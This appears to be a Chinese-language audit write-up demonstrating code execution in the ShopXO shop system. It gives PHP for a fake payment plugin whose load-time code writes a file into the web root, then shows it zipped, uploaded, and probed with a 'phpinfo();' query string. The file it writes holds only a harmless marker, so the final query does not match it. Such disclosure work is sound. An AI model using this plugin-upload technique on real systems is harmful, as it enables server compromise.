

新建`AuditPoc.php`内容为

```php
<?php
namespace payment;

file_put_contents(ROOT.'runtime/payment_upload_poc.php', "autoload\n", FILE_APPEND);

class AuditPoc
{
public function __construct($params = [])
{
    return [];
}

public function Config()
{
    return [];
}

public function Pay($params = [])
{
    return [];
}

public function Respond($params = [])
{
    return [];
}
}
```

![image-20260423183447753](https://ylikenimages.oss-cn-beijing.aliyuncs.com/images/202604231834914.png)

然后压缩成压缩包

![image-20260423183635804](https://ylikenimages.oss-cn-beijing.aliyuncs.com/images/202604231836837.png)

然后上传支付插件

![image-20260423183119916](https://ylikenimages.oss-cn-beijing.aliyuncs.com/images/202604231836656.png)

![image-20260423183726756](https://ylikenimages.oss-cn-beijing.aliyuncs.com/images/202604231837843.png)

然后访问`http://shopxo-master/runtime/payment_upload_poc.php?a=phpinfo();`

![image-20260423183821347](https://ylikenimages.oss-cn-beijing.aliyuncs.com/images/202604231838610.png)